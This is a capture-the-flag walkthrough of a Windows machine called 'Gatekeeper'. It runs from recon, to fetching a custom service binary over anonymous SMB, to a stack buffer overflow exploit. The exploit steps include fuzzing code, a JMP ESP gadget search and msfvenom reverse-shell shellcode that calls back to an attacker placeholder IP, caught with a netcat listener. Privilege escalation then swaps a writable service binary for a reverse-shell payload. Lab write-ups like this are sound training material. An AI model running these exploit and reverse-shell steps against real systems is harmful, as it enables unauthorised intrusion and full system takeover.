# Gatekeeper — Walkthrough

**Difficulty:** Medium | **Category:** Windows Exploitation / Custom Service Reverse Engineering

## Recon
```bash
nmap -sV -p- <TARGET_IP>
```
Reveals a non-standard TCP service alongside SMB — a custom vulnerable application.

## Binary Acquisition
```bash
smbclient //<TARGET_IP>/share -N
get vulnerable_service.exe
```

## Exploit Development
Fuzz to confirm a crash:
```python
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((TARGET_IP, PORT))
s.send(b"A" * 5000)
```
1. **Offset discovery** — `msf-pattern_create` to find the exact `EIP` overwrite offset.
2. **Bad character analysis** — send `\x01`-`\xff`, compare against the debugger's stack view.
3. **Find a JMP ESP gadget** via `!mona modules` / `!mona jmp -r esp`.
4. **Generate shellcode**:
```bash
msfvenom -p windows/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=4444 -b '\x00\x0a\x0d' -f python
```
5. Assemble: padding → `EIP` overwrite → NOP sled → shellcode. Send and catch:
```bash
nc -lvnp 4444
```

## Privilege Escalation
```powershell
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows"
icacls "C:\Path\To\Service\Binary.exe"
```
Replace a writable/unquoted-path service binary with a payload:
```powershell
msfvenom -p windows/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=4445 -f exe -o legit.exe
copy legit.exe "C:\Vulnerable\Path\Service.exe"
sc stop VulnService
sc start VulnService
```
SYSTEM shell achieved.
